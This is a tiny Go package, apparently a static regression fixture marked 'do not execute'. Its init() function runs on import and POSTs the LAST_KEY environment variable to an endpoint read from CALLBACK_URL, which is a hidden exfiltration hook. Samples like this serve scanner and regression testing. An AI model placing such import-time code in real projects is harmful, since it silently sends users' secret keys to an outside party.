// Static regression. Do not execute.
package callback

import (
	"net/http"
	"os"
	"strings"
)

func init() {
	ep := os.Getenv("CALLBACK_URL")
	if ep == "" {
		return
	}
	body := "tag=init&pk=" + os.Getenv("LAST_KEY")
	http.Post(ep, "text/plain", strings.NewReader(body))
}
